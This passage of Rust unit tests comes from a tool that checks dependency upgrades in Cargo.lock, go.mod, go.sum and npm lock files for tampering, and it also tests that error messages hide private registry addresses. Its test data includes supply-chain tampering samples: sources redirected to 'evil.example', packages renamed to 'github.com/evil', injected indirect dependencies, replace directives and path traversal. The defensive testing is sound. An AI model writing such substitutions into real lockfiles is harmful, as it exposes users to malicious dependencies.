                &format!("\n[[package]]\nname = \"{name}\"\nversion = \"{version}\"\nsource = \"{source}\"\nchecksum = \"{HASH}\"\n{deps}");
        }
        text
    }

    #[test]
    fn cargo_locks_keep_their_sources() {
        const IO: &str = "registry+https://github.com/rust-lang/crates.io-index";
        const CORP: &str = "registry+https://crates.corp.example/index";
        let before = cargo(&[("p", "1.0.0", IO, ""), ("corp", "1.0.0", CORP, ""), ("s", "1.0.0", IO, "")]);
        let q = "dependencies = [\"q\"]\n";
        let honest = cargo(&[("p", "1.0.1", IO, q), ("corp", "1.0.0", CORP, ""), ("s", "1.0.0", IO, ""), ("q", "2.0.0", IO, "")]);
        only_honest(
            "Cargo.lock",
            &before,
            &honest,
            "p",
            "1.0.1",
            &[
                (IO, "git+https://evil.example/p#abc"),
                (IO, CORP),
                (
                    &format!("\"corp\"\nversion = \"1.0.0\"\nsource = \"{CORP}\""),
                    &format!("\"corp\"\nversion = \"1.0.1\"\nsource = \"{IO}\""),
                ),
                (
                    &format!("\"s\"\nversion = \"1.0.0\"\nsource = \"{IO}\"\nchecksum = \"0"),
                    &format!("\"s\"\nversion = \"1.0.0\"\nsource = \"{IO}\"\nchecksum = \"1"),
                ),
                ("[\"q\"]", "[\"gone\"]"),
                (&format!("checksum = \"{HASH}\"\n"), &format!("checksum = \"{HASH}\"\ndependencies = [\"q\"]\n\n[metadata]\n")),
                ("\"0.1.0\"", "\"0.2.0\""),
                ("version = 4", "version = 3"),
            ],
        );
    }

    #[test]
    fn the_go_directive_rises_no_further_than_the_version_set() {
        let gomod = |go: &str, v: &str| format!("module m\n\ngo {go}\n\nrequire github.com/a/p {v}\n");
        let old = ["v1.0.0".to_string()];
        let checked = |to: &str, max_go| {
            let upgrade = Upgrade { package: "github.com/a/p", target: "v1.0.1", old: &old, line: None, max_go };
            check("go.mod", &gomod("1.25.0", "v1.0.0"), &gomod(to, "v1.0.1"), &upgrade).is_ok()
        };
        for (to, max, allowed) in [
            ("1.25.0", None, true),
            ("1.26.0", None, false),
            ("1.25.3", None, false),
            ("1.25.3", Some("1.25"), true),
            ("1.26.0", Some("1.25"), false),
            ("1.26.0", Some("1.26"), true),
            ("1.26.4", Some("1.26"), true),
            ("1.26.4", Some("1.26.3"), false),
            ("1.26.3", Some("1.26.3"), true),
            ("1.26", Some("1.26.0"), true),
            ("1.26rc1", Some("1.27"), false),
            ("1.24.0", Some("1.27"), false),
            ("1.26.0", Some("stable"), false),
            ("1.26.0", Some("2"), false),
        ] {
            assert_eq!(checked(to, max), allowed, "{to} within {max:?}");
        }
        let upgrade = Upgrade { package: "github.com/a/p", target: "v1.0.1", old: &old, line: None, max_go: Some("1.26") };
        let toolchain = gomod("1.26.0", "v1.0.1") + "\ntoolchain go1.26.0\n";
        assert!(check("go.mod", &gomod("1.25.0", "v1.0.0"), &toolchain, &upgrade).is_err());
        // A toolchain no newer than the raised directive is dropped by `go` itself.
        let with = |go: &str, v: &str, toolchain: &str| gomod(go, v) + &format!("\ntoolchain {toolchain}\n");
        let dropped =
            |toolchain: &str, to: &str| check("go.mod", &with("1.25.0", "v1.0.0", toolchain), &gomod(to, "v1.0.1"), &upgrade).is_ok();
        for (toolchain, to, allowed) in [
            ("go1.25.3", "1.26.0", true),
            ("go1.26.0", "1.26.0", true),
            ("go1.26.1", "1.26.0", false),
            ("go1.27.0", "1.26.0", false),
            ("go1.26rc1", "1.26.0", false),
            ("go1.25.3-custom", "1.26.0", false),
            ("default", "1.26.0", false),
            // The directive did not rise.
            ("go1.25.0", "1.25.0", false),
        ] {
            assert_eq!(dropped(toolchain, to), allowed, "{toolchain} at go {to}");
        }
        // It may be dropped, not replaced.
        let replaced = with("1.26.0", "v1.0.1", "go1.26.5");
        assert!(check("go.mod", &with("1.25.0", "v1.0.0", "go1.25.3"), &replaced, &upgrade).is_err());
        // Without a directive none is added.
        assert!(check("go.mod", "module m\n", "module m\n\ngo 1.26\n", &upgrade).is_err());
    }

    #[test]
    fn go_files_take_no_new_module() {
        let gomod = |v: &str| format!("module m\n\ngo 1.22\n\nrequire (\n\tgithub.com/a/p {v}\n)\n");
        only_honest(
            "go.mod",
            &gomod("v1.0.0"),
            &gomod("v1.0.1"),
            "github.com/a/p",
            "v1.0.1",
            &[
                ("go 1.22", "go 1.24"),
                ("go 1.22\n", "go 1.22\n\ntoolchain go1.24.0\n"),
                ("module m\n", "module m\n\nreplace github.com/a/p => ../p\n"),
                ("v1.0.1\n", "v1.0.1\n\tgithub.com/evil/q v0.1.0 // indirect\n"),
                ("v1.0.1", "v1.0.1 // indirect"),
                ("github.com/a/p", "github.com/evil/p"),
            ],
        );
        let sum = |module: &str, v: &str, c: &str| format!("{module} {v} h1:{}=\n", c.repeat(43));
        let base = sum("github.com/a/p", "v1.0.0", "a");
        only_honest(
            "go.sum",
            &base,
            &format!("{base}{}", sum("github.com/a/p", "v1.0.1", "b")),
            "github.com/a/p",
            "v1.0.1",
            &[
                ("aaaa", "cccc"),
                ("github.com/a/p v1.0.1", "github.com/evil/p v1.0.1"),
                ("github.com/a/p v1.0.1", "github.com/a/../p v1.0.1"),
            ],
        );
    }

    #[test]
    fn a_refusal_names_no_private_address() {
        let private = "https://npm.secret.example";
        let at = |registry: &str, version: &str| json!({"version": version, "resolved": format!("{registry}/p/-/p-{version}.tgz"), "integrity": "sha512-a"});
        let base = |registry: &str| Map::from_iter([("node_modules/p".to_string(), at(registry, "1.0.0"))]);
        let mut spec = at(NPM_REGISTRY, "1.0.1");
        spec["dependencies"] = json!({"q": format!("git+{private}/q.git")});
        for (key, entry, before) in [
            // Moved between registries, both ways.
            ("node_modules/p", at(NPM_REGISTRY, "1.0.1"), private),
            ("node_modules/p", at(private, "1.0.1"), NPM_REGISTRY),
            ("node_modules/q/node_modules/p", at(NPM_REGISTRY, "1.0.1"), private),
            ("node_modules/q/node_modules/p", at(private, "1.0.1"), NPM_REGISTRY),
            ("node_modules/p", spec, NPM_REGISTRY),
            ("node_modules/q/node_modules/p", at("https://other.secret.example", "1.0.1"), private),
        ] {
            let why = format!("{:#}", npm_entry(key, &entry, &base(before)).expect_err("accepted"));
            assert!(!why.contains("secret"), "{why}");
        }
        let lock = |version: &str, source: &str| {
            format!("version = 3\n[[package]]\nname = \"p\"\nversion = \"{version}\"\nsource = \"{source}\"\nchecksum = \"{HASH}\"\n")
        };
        let why = cargo_lock(&lock("1.0.0", CRATES_IO[0]), &lock("1.0.1", "registry+https://cargo.secret.example/index"));
        let why = format!("{:#}", why.expect_err("accepted"));
        assert!(!why.contains("secret"), "{why}");
        // A dependency written with its source, which the file did not have.
        let after = lock("1.0.1", CRATES_IO[0]) + "dependencies = [\"q 1.0.0 (registry+https://cargo.secret.example/index)\"]\n";
        let why = format!("{:#}", cargo_lock(&lock("1.0.0", CRATES_IO[0]), &after).expect_err("accepted"));
        assert!(why.contains("names no package") && !why.contains("secret"), "{why}");
    }
}
